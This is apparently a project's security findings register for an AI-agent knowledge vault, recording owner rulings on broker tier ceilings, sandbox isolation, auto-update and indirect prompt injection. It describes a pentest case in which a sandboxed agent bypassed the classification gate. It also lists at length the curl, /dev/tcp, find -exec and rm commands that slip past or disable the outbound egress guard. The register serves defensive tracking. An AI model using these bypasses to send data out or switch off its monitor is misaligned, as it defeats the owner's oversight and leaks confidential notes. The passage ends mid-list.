# Accepted security findings

Findings a reviewer will raise again, with the ruling that says why they stay.

This file exists because an external scan cannot see a decision. Three of the
fourteen findings in the 2026-08-25 Codex round were already settled — one of
them on the same day the commit that "introduced" it landed — and without a
written record each future scan re-raises them, each triage costs the same
reading, and a real finding sits in the same list as a resolved one.

**What belongs here:** a risk the owner chose to carry, with the reasoning and
whatever bounds it. **What does not:** anything still being argued, and anything
where "accepted" means "not looked at yet". An entry with no ruling behind it is
a defect being laundered into a decision.

Each entry names its mitigation separately from its acceptance, because the two
decay differently: a mitigation can silently stop working while the ruling still
reads as current.

---

## Closed 2026-09

Findings closed by the `security-followup-2026-09-01` plan, one line each so
the next assessment starts from what actually shipped rather than the plan's
intent. s01 recorded the owner's per-finding rulings in
`_evidence/security-followup/approvals.json`.

This index was written by s11. The plan's remaining sessions (s05c, s05d
and the s12 acceptance review) had not run when it was written, so a line
here reflects the state at s11 — s12 is the session that reconciles it.

- **M-2** (s06) — the outbound term guard (SEC-07) now watches every tool that
  can send text out (`WebSearch|WebFetch|Bash|PowerShell|Write|Edit|
  NotebookEdit|Read|Grep|Glob|mcp__.*`), fails CLOSED on a `check-egress`
  error, and the repo-local `Bash(python3 *)` allow that let a shell command
  bypass it entirely is removed.
- **M-3** (s05, s05b) — the concealment scan at the handler boundary detects
  white-on-white text, sub-2px text, off-page text and non-English hidden
  instructions; hardened over six adversarial rounds to 0/538 over-fire on the
  reference corpus, with a per-document `full`/`unknown`/`incomplete` coverage
  attestation derived from what the walker actually read.
- **M-4** (s07) — the Cowork sandbox bootstrap refuses to run without a
  matching `SHA256SUMS` file (gone since 2026-12-27 with the compiled program that the
  file covered; it never covered the engine source); the plugin marketplace ref is pinned to a tag
  (`v0.20.35`) instead of a moving branch.
- **M-5** (s11, this session) — the vendor posture register said all three AI
  vendors were unverified and should run only against a projected workspace;
  practice (A-01) is the full vault to all three. Retired per the owner's
  ruling (Option A) rather than rewritten — see the note at A-01 and
  `docs/operations/egress-provider-posture.md`.
- **M-6** — the owner refused replacing the weekly synthesis model's free-text
  session-memory writes with a fixed-shape summary line (loss L5). **Not
  closed** — recorded as an accepted risk at **A-08**.
- **M-7** (s03) — the audit chain hashes raw bytes, not text-mode-translated
  ones, and its own log reader splits strictly on `b"\n"`, so a CR-only edit
  or an embedded `0x0b` can no longer hide from `verify-audit`;
  `verify-audit --allow-empty` covers a vault with no signed note yet.
- **M-8** (s04) — frontmatter gets a line-anchored split, and a Word or
  PowerPoint file whose UNCOMPRESSED size exceeds 256 MB is quarantined. The
  third leg — rewriting a sandbox `type: decision` draft to `type: note` — was
  refused (loss L7). **Partially closed** — the size bound shipped; the
  rewrite is recorded as an accepted risk at **A-07**.
- **M-9** (s02) — the Cowork VM's trust anchor (`pinned-verify.json`) now
  stages inside the workspace runtime dir, beside the signed summary it
  verifies, instead of inside the vault's own runtime folder.
- **Low-01** (s09) — a live argv leak in `audit.py::provision_signing_key`
  fixed (moved to stdin); `$BRAINIAC_ENGINE_SRC` is now uid-checked; the `uv`
  bootstrap in `install.sh`/`install.ps1` is checksum-verified. A plaintext
  backup's missing-manifest restore was refused (loss L8). **Partially
  closed** — recorded as an accepted risk at **A-10**.
- **Low-02** (s10) — `BRAIN_READ_LOG=0` now prints a notice instead of
  silently disabling the broker's own read record; the broker's
  `alerts`/`exceptions` verbs strip absolute vault paths; the full exceptions
  page applies `$BRAIN_DEFAULT_MAX_TIER`; `<title>` strips control characters;
  an ingest stem that slugs to empty gets a hash suffix. (Also fixed along the
  way, not part of the plan's original scope: the OOXML member-count cap did
  not bound memory until the count was checked before `zipfile.ZipFile()`
  construction rather than after.)
- **Low-03** (s10b) — the OCR page budget now counts images, not pages, so a
  text-only page spends nothing against it. Declassification alerting and the
  signed ceiling's staleness clock were confirmed already shipped, not
  rebuilt.
- **Low-04** (s09b) — every `actions/checkout` step across 9 GitHub Actions
  workflows (11 steps) now sets `persist-credentials: false`.

---

## A-01 · MCP defaults to the full vault for host clients

**Raised as:** "MCP default now exposes full vault to LLM clients" (high),
against `9f9284b`, 2026-08-17.

**Ruling:** the owner's, 2026-08-17 — the same day. The host MCP server reads
the full vault. `HOST_MCP_DEFAULT_MAX_TIER` is deliberate, not a regression.

**The reasoning:** the classification gate exists to bound what leaves the host
toward an *untrusted* leg. A host MCP client is the owner's own desktop
application reading the owner's own vault on the owner's own machine; capping it
at Internal by default made the owner's tools worse at their job without moving
anything across a trust boundary.

**Corrected 2026-09-01.** This paragraph used to end "`--role vm` still
defaults to Internal, which is where the boundary actually is". That sentence
was FALSE on the live path and it is worth keeping the correction visible: the
Cowork leg does not reach the vault through `--role vm` at all. It arrives
through a Claude Desktop MCP stanza that carries no role, so it reads at the
HOST ceiling — the full vault — exactly like the owner's own Desktop app.
`connect.py` has never written a `BRAIN_ROLE`, so there was never a moment when
that sentence was true of Cowork.

**And the owner ruled 2026-09-01 that this is intended, not a gap.** Reading a
high-tier note is what Brainiac is FOR: "the purpose of brainiac is to work and
access all kind of information the user has access to". The trust boundary is
not what an agent may READ. It is what can LEAVE without the owner deciding.
That is why the residual is tracked as a prompt-injection question (A-06) and
not as a read-ceiling one.

**What still bounds it:** `--max-tier` and `$BRAIN_DEFAULT_MAX_TIER` narrow any
individual client, and the VM leg's own default is unchanged.

**What would reopen it:** the host MCP server becoming reachable by anything the
owner does not control — a remote transport, a shared machine, a client that
relays to a third party. Note that a sandboxed agent reading through the broker
is NOT that case by itself; it becomes that case if the sandbox gains an
outbound channel the owner does not review (A-06).

**Raised again as VULN-3419 (external pentest, created 2026-10-15, received
2026-10-28):** "MCP Broker Egress ceiling affects all VM untrusted legs" — a
Cowork session with a signed VM cap of `Internal` read an MNPI note through the
broker. This entry is the answer. Its one new point is true: every client of
one vault's broker entry shares that entry's ceiling, so two Cowork workspaces
cannot sit at different tiers of the SAME vault; a lower-trust use gets its own
vault, whose Desktop entry carries its own `BRAIN_MAX_EGRESS_TIER`. What the
finding fairly caught is that AGENTS.md rule 2 described the signed VM clamp
without saying it binds only the VM's own CLI, so the Cowork agent reported
its cap as `Internal`; that paragraph now names the broker's ceiling.

**Raised a third time in a risk assessment (received 2026-12-22), with
VULN-3420 (Info): note content reaches the model provider.** Owner ruling the
same day: Brainiac gets no tier limit of its own. A file a user attaches to the
assistant and a note the assistant reads from Brainiac reach the same provider,
so ONE data rule, the assistant's, covers both. `BRAIN_MAX_EGRESS_TIER` stays
available for a deployment that wants a cap. What the ruling does not cover is
prompt injection (A-06): a poisoned document kept in a vault comes back in later
answers, which an attachment does not.

**This ruling superseded the vendor posture register (M-5, 2026-09-04).**
`docs/harness-allowlist.json` and `docs/operations/egress-provider-posture.md`
§4 said all three AI harnesses were unverified PENDING and should run only
against a projected workspace — a document that never agreed with this
ruling. Loss L4 (`approvals.json`, decided 2026-09-02, Option A) retired the
register rather than rewriting it to match: `egress.is_allowed()` (the only
code that read it as a gate) and its test are removed, and the JSON file is
marked `retired: true` pointing back here.

---

## A-02 · The COS model legs keep a filesystem read primitive

**Raised as:** "COS model leg can read arbitrary host files" (critical), against
`4c9354b`, 2026-08-17.

**Ruling:** the owner's — recorded in `tools/cos_nightly.sh` at the
`MODEL_TOOLS` gate, under "THE THIRD CHANNEL IS STILL OPEN, DELIBERATELY". The
`Read,Glob` grant stays, so the rest of the grounding design's D12/D12a
(`--tools ""`, the category leg's prompt on stdin, a scratch cwd outside the
repo) is not shipped.

**The reasoning is measured, not assumed.** The finding is correct on its
mechanics and the design's own probe proved it first: with this exact grant, a
leg whose working directory was an empty temp workspace read an absolute path
outside it and printed the token. **Working directory scopes nothing.** The
comment in that file used to claim the leg could not reach "one byte of this
disk"; that clause was false, and it now says so.

**What still bounds it:** writing is closed, not merely discouraged — a blanket
`Edit(//**)` deny drops every file-editing tool, tested against a known positive
that provably writes. Two of the three context channels are closed on the legs
themselves: `--setting-sources ""` stops the SessionStart hooks injecting vault
session memory into every leg, and `--no-session-persistence` stops each leg's
stdin being persisted as a transcript outside every retention clock. Grounding
runs in front of the open read primitive, and `cos_judge.py --judge` validates
every verdict against a closed vocabulary, so injection can bend a verdict but
not smuggle one past the gate.

**What would reopen it:** the legs being fed content from a wider surface than
the owner's own mailbox, or the judge's closed vocabulary being relaxed.

---

## A-03 · The nightly updates itself without a human present

**Raised as:** "Unattended nightly update enables supply-chain RCE" (high),
against `8ff852d`, 2026-07-27.

**Status: mitigated 2026-08-25, and the acceptance narrowed to what the
mitigation does not cover.** It stood as "accepted, and NOT mitigated" until the
owner ruled on it that day.

**The reasoning:** auto-update is the feature. A second brain that silently runs
a version from weeks ago is the failure this was built to prevent, and requiring
a human at 02:00 means no update ever happens. The finding is right that a
compromised index, account, or plugin marketplace executes code as the local
user, with the vault, the index and the signing key environment in reach — and
right that the post-update doctor check cannot help, because install hooks have
already run by then.

**The owner's ruling, 2026-08-25:** require an attestation match before an
UNATTENDED upgrade, and leave the attended one alone.

**What bounds it now.** PyPI accepts a PEP 740 attestation only from a Trusted
Publisher, so "did this build come from the same repository and workflow as
every other release" is a question the index can answer and an account takeover
cannot fake. `brain.attestation.verify_publisher` asks it before
`_maybe_auto_update` installs anything; a version that carries no attestation,
carries one naming a different publisher, or cannot be checked at all is held
(`auto_update: "held"`, notify key `update:attestation-held`) and the owner is
told to run `brain update` himself. Every uncertainty fails CLOSED, including an
unreachable index — the cost of that is one skipped upgrade.

**The attended path is deliberately NOT gated.** `brain update` calls
`brain_update.run_update` directly and never touches `_maybe_auto_update`, so
when the owner directs it the whole chain runs end to end. His direction is the
authority; the risk this guards is unattended execution, not upgrading. The
split is asserted, not assumed —
`tests/test_attestation_gate.py::test_the_attended_path_is_not_gated`.

**What is still accepted.** The gate proves the ORIGIN of the build, never its
CONTENT: a compromised repository or workflow publishes an attested malicious
wheel and passes. It also cannot help until a release actually carries an
attestation — every version up to and including 0.20.29 predates publishing from
CI, so the first attested release is the first one this can admit, and until then
every unattended upgrade is held. `requirements.lock` is hash-pinned and audited
weekly by `supply-chain.yml`, but the update path installs the published wheel,
not the lock.

**Still worth revisiting, in order of cost:** pinning the update channel to a
known index; holding unattended updates to a version already seen for N days.
Neither is implemented.

---

## A-04 · A deliverable's tier marker is trusted from the drop tree

**Raised as:** "Untrusted deliverable tier marker can downgrade ingestion"
(medium), against `0714942`, 2026-08-25.

**Status: mitigated 2026-08-26 with a DETECTION control, and the acceptance is
the prevention that is deliberately not built.**

**The finding is correct and was reproduced before anything was decided.** With
no control file the lane admits a drop at `MNPI`; one line of `Internal` in
`inbox/_deliverables/.classification` takes it to `Internal`, and it stays there
for every future drop into that folder. A malformed value already fails closed
(EXC-01) — only a well-formed LOWER value is trusted. That tree is the same one
the payload arrives in, so anything able to write the vault can plant it.

**Why it is worse than its severity suggests.** The result is that the HOST
signs a note at the lower tier. That is the host-only signing boundary, the same
one that made the sign-drain finding a real gap rather than an entry in this
file.

**Why raise-only is not the fix.** `MNPI` is the top tier, so the control file
exists ONLY to declassify. A rule admitting only higher values does not repair
the feature, it removes it — every deliverable would be `MNPI` forever, and the
lane's whole purpose is letting an owner say "this project's outputs are fine at
Internal".

**The owner's ruling, 2026-08-26:** honour the tier, and report every
declassification. Visibility rather than prevention, which is the same posture
already chosen for the larger sandbox question (VULN-3385): where a control
cannot prevent, it must at least make the event impossible to miss.

**Re-checked 2026-08-30, Closed Stacks close-out.** This citation named
VULN-3385 as the precedent for "visibility over prevention", on the
assumption that Closed Stacks might CLOSE 3385 by making prevention
available there — which would have weakened this entry's precedent. It did
not: s01's checkpoint measured that no per-caller ceiling exists for the
Cowork leg (`docs/operations/closed-stacks-s01-foundation-evidence.md` §4),
so VULN-3385 stayed OPEN as a mitigation, in the exact same
detection-not-prevention posture this entry cites (see A-05 below and
`docs/security/vuln-3385-risk-reduction.md`). **The citation is REAFFIRMED on its
own merits, not weakened** — no change needed to this entry.

**What bounds it now.** Every drop admitted below the lane default is recorded
on the ingest report and shaped into an `action_required` finding carrying a
`notify_key`, so it reaches `brain alerts` at session start rather than dying in
a launchd log. The operator recognises a declassification they made, and sees
one they did not. The finding reports COUNTS AND TIERS ONLY — never the project
folder, never the filename — because that text is persisted verbatim into
`.brain/notify-sent/current.json`, which a Cowork VM session can read, and a
`_deliverables/<project>/` folder name is exactly where a client name sits. That
is the escalation the quarantine banner carried until 2026-08-25.

**What is still accepted: the plant itself is not prevented.** A control file
written by something other than the owner is honoured, and the note is signed at
its tier. Detection is same-run, not pre-write, so the window is one ingest.

**The prevention that is available, and was deliberately deferred.** Require the
control file to be host-signed, reusing `brain.vm_ceiling`'s machinery — the
pinned-anchor verify already built for VULN-3386, and the public key
`brain audit-pubkey` already exports. It is roughly fifty lines plus a verb. It
was not taken now because it is a BREAKING change for every existing
deployment: unsigned markers stop working and those folders return to `MNPI`
until re-staged. Worth taking if a reviewer declines the detection control.

**What would reopen it:** the drop tree becoming writable by anything further
from the owner than a local sandbox, or a declassification arriving that the
alerts channel did not surface.

---

## A-05 · VULN-3385 — the Cowork mount read/write bypass

**Raised as:** a penetration test asked for a simple search; the Cowork agent
skipped the `brain` CLI and read a Restricted-tier note straight off disk. The
sandbox had the vault folder attached read-write over VirtioFS, so any ordinary
file tool bypassed the classification gate entirely, left no record, and could
write into `vault/` with no draft-approval path.

**Status: CLOSED 2026-09-01 by owner ruling. The bypass is fixed; what was
being tracked as its residual was never a defect.**

It read MITIGATED-AND-OPEN from 2026-08-30 until 2026-09-01. That status came
from s01's checkpoint (approved 2026-08-27T22:55:03), whose acceptance criteria
made closure conditional on a per-caller tier ceiling for the Cowork leg. No
such ceiling exists, so the finding stayed open against that test.

**The owner ruled 2026-09-01 that the test was the wrong one.** Retrieving a
high-tier note is functionality, not a vulnerability — the ruling already
recorded at A-01, applied here. The incident was that a Cowork agent read a
note *off disk*: unfiltered, unrecorded, with write access, and with no way to
see it had happened. Every part of that is fixed and re-measured (below). What
remained was an agent obtaining a note through the sanctioned, filtered, logged
broker — which is the product working.

**The one real residual moved, it did not disappear.** If an agent may read
anything the owner may read, the question that matters is whether it can send
anything out without the owner deciding. That is a prompt-injection question,
and it is now tracked on its own terms at **A-06**, where the controls built
for it (SEC-07, the two unattended injection alarms, the self-filling decoder
ring) actually belong. Keeping A-05 open was using a closed bypass as a
stand-in for a live injection question, which made both harder to reason about.

**What would reopen A-05 specifically:** a vault folder attached to a Cowork
workspace again, or any path that reads a note without passing the broker's
classification filter and read record. `tests/test_direct_file_read_relocated.py`
and `tests/test_cowork_staging_off_the_mount.py` fail if either returns.

**What is fixed, re-measured at register-writing time (2026-08-30):**
- The vault is off the Cowork mount. The registered workspace is data-free —
  nothing moved, the old attachment was simply detached and a new, vault-less
  one registered in its place (owner Ruling 1, 2026-08-29). No note body is
  recoverable from the new workspace by path, glob, or content search
  (`tests/test_direct_file_read_relocated.py` + `tests/test_cowork_staging_off_the_mount.py`,
  55/55 passed).
- Every vault-note read verb now reaches the vault only through the host
  `brain-mcp` broker, which applies the same classification filter as the CLI
  (`tests/test_mcp_broker_seam.py` + `tests/test_mcp_tool_surface.py`, 83/83
  passed).
- The broker's audit-record write is fail-CLOSED: a read whose SEC-06 record
  cannot be written now raises instead of returning content silently. Before
  this plan the same path read `except Exception: pass  # never let logging
  fail a read`; that line is gone from the broker leg.
- The 14 shipped Cowork skill bundles were rewritten to call the broker's
  tools instead of shelling a CLI verb against a mounted vault (s06b,
  `tests/test_cowork_skill_bundles.py` + `tests/test_cowork_skill_verbs.py`,
  50/50 passed), released to the skill marketplace as version 0.20.32.
- **Both live Cowork workspaces on this host are now cut over** (added
  2026-08-30, after the plan's acceptance review). The plan cut over one
  workspace; the host registry named three. The acceptance review found a
  SECOND live registration whose vault still sat inside the attached folder,
  and the mount-leak scan reported 5 recoverable artefacts there. It was cut
  over the same way, its workspace registered, and re-measured: both live
  workspaces now report `current`, `cut_over=True`, 0 artefacts, so the
  keep-it-off gate is armed on both. Two STALE `cowork-vm` registry rows over
  the old folders were deliberately left in place — they were the only signal
  that would fire if those folders were still attached, and only the owner can
  detach them in the Cowork application. **Superseded the same day, and this
  sentence outlived it:** the owner attached both new workspace folders in the
  Cowork app and DETACHED the old ones, so the four rows naming them (2
  `cowork-vm`, 2 `host`) were removed. Re-read 2026-09-01,
  `~/.brainiac/workspaces.json` holds four entries and none names an old
  folder; the signal is absent because the condition it watched for is gone,
  not because it was lost. Record:
  `_plans/closed-stacks-2026-08-27/_evidence/s09/second-workspace-cutover.txt`
  (its own UPDATE paragraph carries the detach).

**What remains true after the closure, and where each part is now tracked.**
None of this is a defect of A-05; it is the design the closure rests on, kept
here so a reader is not surprised by it.
- **No per-caller tier ceiling exists.** The broker's egress ceiling
  (`mcp_verbs._egress_ceiling_tier`) reads only the process-wide
  `$BRAIN_MAX_EGRESS_TIER` env var — it cannot tell a Cowork caller from a
  host one. Re-measured live (2026-08-30, after review): all FOUR `brain-mcp` entries in this machine's Claude Desktop config carried `BRAIN_MAX_EGRESS_TIER=MNPI` (full vault) and none set `BRAIN_ROLE`. **Re-measured 2026-09-01, and it had drifted:** ONE stanza read `Internal` while a SECOND stanza over the very same vault read `MNPI` — one vault answering two ways depending on which entry asked, which is the "answers from scraps" failure `connect.py`'s own comment names. The owner re-ran `brain connect --max-tier MNPI` the same day and all four read `MNPI` again. **No entry has ever set `BRAIN_ROLE`, so the finding itself never moved** — only the count did, twice, which is why it is re-read rather than quoted. (Stanza names are deliberately not written here: they carry a client identifier, and this file ships).
  The first probe reported 2 and inspected 2 — two client-named entries
  were never looked at. They carry the same values, so the conclusion held,
  but a count is a measurement and this one was short.
  `connect.py`'s Desktop-config builder never writes `BRAIN_ROLE` at all — a
  finding s06b raised for a later session, and no session in this plan
  closed it. **A Cowork session can still retrieve the same Restricted-tier
  note the penetration test read** — through the sanctioned, filtered,
  logged tool now, rather than an invisible bypass, which is the entire
  difference a mitigation buys. **Re-measured 2026-09-01 after 0.20.35:
  unchanged** — `connect.py` still writes only `BRAIN_MAX_EGRESS_TIER` and
  never a role, and all four live stanzas read `MNPI` with no role set.
- **The outbound channel is now guarded on the HOST leg only (SEC-07,
  0.20.35).** `brain check-egress` refuses a tool-call argument carrying a
  term the vault classifies `Confidential` or above, wired as a Claude Code
  `PreToolUse` hook, with a ring the nightly fold derives from the vault's own
  `project` notes so it is not left empty. The two indirect-injection
  detectors (SEC-05 concealed instructions, SEC-06 bulk reads) also moved out
  of the CLI body into the unattended Tuesday fold. **This does not narrow
  A-05 and does not move its status.** It closes an exfiltration channel the
  acceptance never covered, and it is ENFORCED only where Claude Code hooks
  run — the host. On the Cowork leg the rule ships as prose in the staged
  `AGENTS.md` and nothing fires it automatically, so the leg this entry is
  about holds an instruction, not a mechanism.
- **Two broker-side leaks the S01 probes measured as live — CLOSED
  2026-08-30, same day, owner option A.** The owner kept the full-vault
  ceiling (the ruling above stands) and had both leaks closed in code rather
  than accepted. (a) The EXISTENCE ORACLE: `get`/`read` now return the
  absent-shaped `egress` report whenever nothing surfaced, so a clamped caller
  reads the same answer for a withheld id and a missing one; the host read
  record still counts the withheld note. Wiring a per-caller ceiling later no
  longer arms a metadata leak. (b) `vault_languages` now gates the note list
  under its `max_tier`, leaves a SEC-06 row, and counts only admitted notes —
  it left `BODYLESS_TOOLS`, so the "a record of every read" guarantee holds
  without a qualifier. `tests/test_closed_stacks_s01_egress_probes.py` asserts
  the FIX now, with a known negative beside each. Still accepted, recorded not
  changed: the same counter on `bases_query`'s predicate and the ranked verbs
  (survey `recorded_not_changed[0]`).
- ~~**The CLI's own record-write path is still fail-open.**~~ **CLOSED
  2026-08-31**, after this register entry was written. `cli.py` kept the same
  `except Exception: pass` the broker leg dropped, which was moot for a
  genuinely new Cowork workspace (no local vault data left to read — a CLI verb
  against it exits 3, `tests/test_desk_fails_closed.py`, 13/13 passed) but true
  for the host's own shell, the leg `CLAUDE.md` points every session at.
  `brain.cli_read_record` now holds a gated verb's output until its SEC-06
  record is written and exits `5` with the result withheld when it cannot be;
  a verb that gates nothing streams unchanged.
  `tests/test_cli_read_record_fails_closed.py` (7 tests) probes both
  directions. Left as a struck-through line rather than deleted: this register
  is the record of what was accepted and when, and a silently vanished bullet
  reads as one that was never raised.
- **No per-session original-document hand-off exists.** The design that would
  have staged one archived file per session behind a lease was retired by
  owner ruling (2026-08-27): Claude Desktop forwards no per-session identity
  the broker can trust, so there is no way to bind a staging directory to one
  caller. `brain authorize-original` is host-only and records a disclosure
  decision only, never bytes; actual delivery is a host operator running
  `brain project --dest <dir> --max-tier <tier>` by hand.

**What would reopen it further, or close it:** a per-caller tier ceiling
actually wired to the broker's registration (the `BRAIN_ROLE` gap above is
the first blocker), or a real per-session hand-off mechanism, which needs
Claude Desktop to forward an identity the broker can trust — neither of which
exists today. This list also named "the CLI leg's own audit write made
fail-closed" until 2026-08-31; that one is now done, and the finding still
does not close, which is the honest measure of how much it was worth.

**Owner ruling 2026-08-31, on the first item.** The per-caller ceiling was put
to the owner and DECLINED: the full-vault default stands, as ruled on
2026-08-10 and again on 2026-08-17. The reasoning is unchanged — the broker
cannot distinguish a Cowork caller from a host one, so clamping the sandbox
clamps the owner's own Desktop sessions with it, and the part that mattered
(an invisible bypass became a filtered, logged door) is already done. Do not
re-raise this without new information.

**And 2026-09-01, on what that decline meant.** Until this date the record
read the decline as leaving "no path to a closure", making A-05 the terminal
state of VULN-3385. The owner ruled the opposite: a per-caller ceiling was
never the right closure test, because reading a high-tier note is the product
working (A-01). The bypass is what was reported and the bypass is fixed. The
live question is what can LEAVE without the owner deciding, and that is A-06.

Full record for a reader who did not follow the work:
`docs/security/vuln-3385-risk-reduction.md`.

---

## A-06 · Indirect prompt injection on the Cowork leg

**Raised as:** the residual left when A-05 closed. If a sandboxed agent may
read anything the owner may read (A-01), the question that matters is no longer
what it can READ. It is whether text inside an ingested document can make it
send something out without the owner deciding.

**Ruling:** the owner's, 2026-09-01. Accepted at LOW severity, on the reasoning
below, with the controls listed and their limits stated.

**Why it is low — the outbound paths are narrow, and the main one is
owner-gated.**
- The vault is off the Cowork mount, so an injected instruction cannot read a
  note off disk (A-05).
- The normal way anything leaves is a document the agent drafts and the OWNER
  reads and sends. The owner's own framing, and it is the right one: "it's no
  different from email in that part". A human is at the gate.
- The Cowork VM runs behind an **egress allowlist**, not open internet. Our own
  install lane depends on this: HuggingFace is not on it, which is why the ONNX
  model is bundled into the workspace rather than downloaded
  (`docs/cowork-windows-install.md`, rule 2). A sandboxed process cannot post a
  document to an arbitrary host.

**What is built against it.**
- **SEC-07 (0.20.35)** — `brain check-egress` refuses a tool-call argument
  carrying a term the vault classifies `Confidential` or above, wired as a
  Claude Code `PreToolUse` hook. It exists because a tool call's ARGUMENTS are
  not a document and nobody reviews them: a query string leaves before any
  result comes back.
- **The decoder ring fills itself (2026-09-01)** — a nightly fold derives the
  guard's terms from the vault's own `project` notes classified `Confidential`
  or above, so the guard is not inert on a vault nobody curates.
- **Two detectors now run unattended** — the SEC-05 concealed-instruction
  corpus re-scan and the SEC-06 bulk-read alarm moved out of the `brain
  integrity` CLI body into the Tuesday fold, each with its own `notify_key`.
- Ingest marks third-party text `content_trust: untrusted-source`, and the
  SEC-06 read record is fail-closed on both the broker and the CLI.
- **The inbound mirror, closed 2026-09-01.** This entry reasons about what
  can LEAVE. The 2026-09-01 assessment found the opposite direction open: the
  broker's `capture` tool ran `core.capture()` at host role for every client,
  Cowork included, and that branch called `write_note` directly — a sandbox
  capture landed signed and indexed with no untrusted-author checks, and
  `write_note` has no existence check, so it could REPLACE an existing note,
  `raw/` included. Both legs now commit through the one draft lane
  (`draft_drain`): the host stages and drains in the same call, so a capture
  is still retrievable at once, but an existing id is refused
  (`duplicate-id`), a forged `provenance.verified` is stripped, and the id
  cannot escape its subtree. The CLI read leg was brought to broker parity
  the same day: `grep`/`graph-expand` drop above-ceiling notes before
  matching, and `get` answers a withheld id exactly as an absent one
  (owner-approved; until then it exited 2 and printed the tier).

**What is accepted, stated plainly — five limits, none of them guesses.**
1. **SEC-07 does not run inside Cowork.** It is enforced where Claude Code
   hooks run, which is the host. On the Cowork leg `check-egress` is
   `VM_ALLOWED` but nothing fires it, and the rule ships as prose in the staged
   `AGENTS.md`. That is an instruction to the model, not a control — the same
   soft guarantee `brain --role vm alerts` already depends on.
2. **The guard matches declared terms on word boundaries.** It cannot see a
   paraphrase, an undeclared codename, or a fact the model restates in its own
   words. It is a floor, not a seal.
   It also reads the files a command sends. Since 2026-12-31 this includes a file that a
   pipe hands on (`cat f | curl -d @- …`), when a known program that prints files
   (`READERS` in `src/brain/_egress/piped.py`) names it. These still get through:
   - a file that another program reads (`python3 x.py | curl …`, `git show … | curl …`), or
     that a quoted shell reads (`sh -c 'cat f' | curl …`);
   - a file that `find` finds (`find … -exec cat {} \; | curl …`, `find … -exec curl -d @{} …`);
   - a brace list in an upload option (`curl -d @{a,b}.md`), and a group sent to `/dev/tcp`
     (`{ cat f; } > /dev/tcp/…`);
   - a folder (`grep -r x folder | …`, `tar c folder | …`), and a name in a variable
     (`cat $F | …`), as with `curl -d @$F`;
   - a file that one command writes and a later command sends under another name.
   - an option value or a name of digits after a `cd` into a folder that the guard cannot know
     (`cd "$D" && grep --file=f x | …`), because most such words are counts (`head -20`);
   - a file that `scp` or `rsync` copies: the guard judges the text of that command only.
   - a relative file name after a `cd` that may not run (`if …; then cd d; fi`), when a second
     `cd`, a `&`, `sh -c`, `find -exec` or a `case x in (x) cd d` stands between them; and after
     a `cd` into a folder that the same command makes (`mkdir d; cd d; curl -T ../f …`).
3. **On the host, the union follows what a call NAMES on disk, and the primary
   read channel names nothing** (s06 rounds 7-8, 2026-09-03). Each call resolves
   its vault from the host registry, matching the working directory, any
   absolute path in a structured field, and every absolute-looking token in a
   `Bash` command — so `--vault "/alpha/vault"`, `cat /alpha/vault/note.md` and
   `cd /alpha/vault` all count as entering, and every vault a session enters is
   kept in a per-session union, so leaving one does not release its terms. But a
   session also reads through the desk (the host-run `brain-mcp` broker), and an
   MCP read carries no directory and no path — so content from a vault the
   session never entered on disk is held with that vault absent from the union,
   and its terms do not refuse. A path assembled from a shell variable is
   outside it for the same reason. Narrowing this needs the broker to report
   which vault it served, and it is the same shape as limit 1: the guard is a
   floor where the hook fires, never a perimeter.
4. **The guard's control files live in the account it guards** (s06 round 8,
   both reviewers, 2026-09-03). The `.engine` pin names the executable the guard
   trusts, `~/.brainiac/workspaces.json` decides which vault answers, and
   `egress-sessions/<id>` holds every vault this session entered. All three are
   ordinary owner-writable files, and a local `Bash` command sends nothing off
   the host, so writing them used to pass unexamined: one `printf /bin/true >`
   into the pin is a permanent kill switch that `brain doctor` reports healthy,
   and one `rm` erases the union with no way to tell an erased session from a
   quiet one. The guard now REFUSES a call that names any of those files,
   raw or resolved. Since 2026-12-22 (SEC-01) "resolved" covers `~`, `$HOME`,
   variables the command assigns (also by `read`, `printf -v`, `set --` or a function
   call), the text inside `${X:-…}`, globs, relative paths after `cd`, letter case on
   macOS and Windows, a change to a directory that holds the files
   (`rm -rf ~/.claude`), the paths that `find -exec`, `xargs` or a PowerShell pipe hands to
   a command that changes them, and the same in text given to a shell (`sh -c`, a pipe, a
   heredoc, `trap`). Since 2026-12-25 (HLTH-09) a variable with no known value is also
   judged as empty, as Bash reads an unset one: `rm -rf ~/.claude/$X` is refused, and so is
   `rm -rf "$HOME/$X"`, which is `rm -rf ~/` when `X` is empty. A form that cannot become
   empty (`${X:-dist}`, `${X:=dist}`, `${X:?}`) is judged by its default. A word that begins with such
   a variable (`$BUILD/dist`) counts only when what is left still spells out the home
   directory. The rule has two levels. An absolute path, a `cd` into the hooks
   directory and a `Write` are refused for the whole directory. A `~`, `$HOME` or relative
   spelling is refused for the guard's own files only, because sessions run and edit other
   hooks that way. That is a floor and nothing more. These still get through:
   - a path an interpreter computes (Perl, Node, `awk`, a Python heredoc), an archive
     unpacked over the directory, or a helper script or shell alias that writes it;
   - an output path inside a `curl -K` or `wget --config` options file or its standard input,
     and one that `curl` puts together from the URL (`#1#2`) or from its own variables
     (`{{name}}`): the guard judges the common forms, not the values. `curl` and `wget` have
     more spellings than a list can hold, so no further ones are added (2026-12-27);
   - `cd $X && rm -rf .claude`, because Bash goes to the home directory when `X` is unset;
   - a whole directory behind a variable nobody can read before the command runs
     (`rm -rf $X/.claude`). It is allowed on purpose, because every project has a
     `.claude` directory; `$X/.claude/hooks/brainiac-egress-guard.engine` is refused;
   - a loop that reads a listing (`find ~/.claude/hooks | while read -r f; do rm "$f"; done`)
     and an unknown last part (`rm ~/.claude/hooks/$f.engine`);
   - `{ echo '…'; } | sh`, `shift`, a glob inside `${X/a*/b}`, and a command sent back to
     this host with `ssh`;
   - `git -C ~/.claude checkout`, `reset --hard` or `stash -u`, where that directory is
     a repository that tracks the guard;
   - a write to the engine that the `.engine` pin names, which has the same effect as
     a write to the pin.

   Since 2026-12-27 (GUARD-01) four kinds of harmless command pass. Each rule reads one narrow
   shape of the whole command, and what is outside it is still refused although it is often
   harmless:
   - `D="$HOME/.claude backup"; rm -rf "$D/"`: only plain assignments and then only `rm`
     commands, with plain text in the values and in the words. The guard puts the values in
     place and judges the result. A name in capitals (`DIR`) does not count;
   - `find ~/.claude -name '*.log' -mtime +$days -delete`: only one `find` that runs no program,
     after assignments of digits or none. A value from outside the command that is not digits
     is seen only when the hook has the same environment;
   - `find . -ipath '*/cache/*.tmp' -delete`: only the plain end of the pattern counts, so
     `-ipath '*/cache/*'` still counts as every file. A root that is a link whose own name has
     that end is not followed, as with `-name`. A `-name`, `-path` or `-ipath` pattern such as
     `.`, `*.` or `*..` counts as every file, because the start folder can be typed so. A
     pattern with a last `/` or with `\.` is not covered, as before;
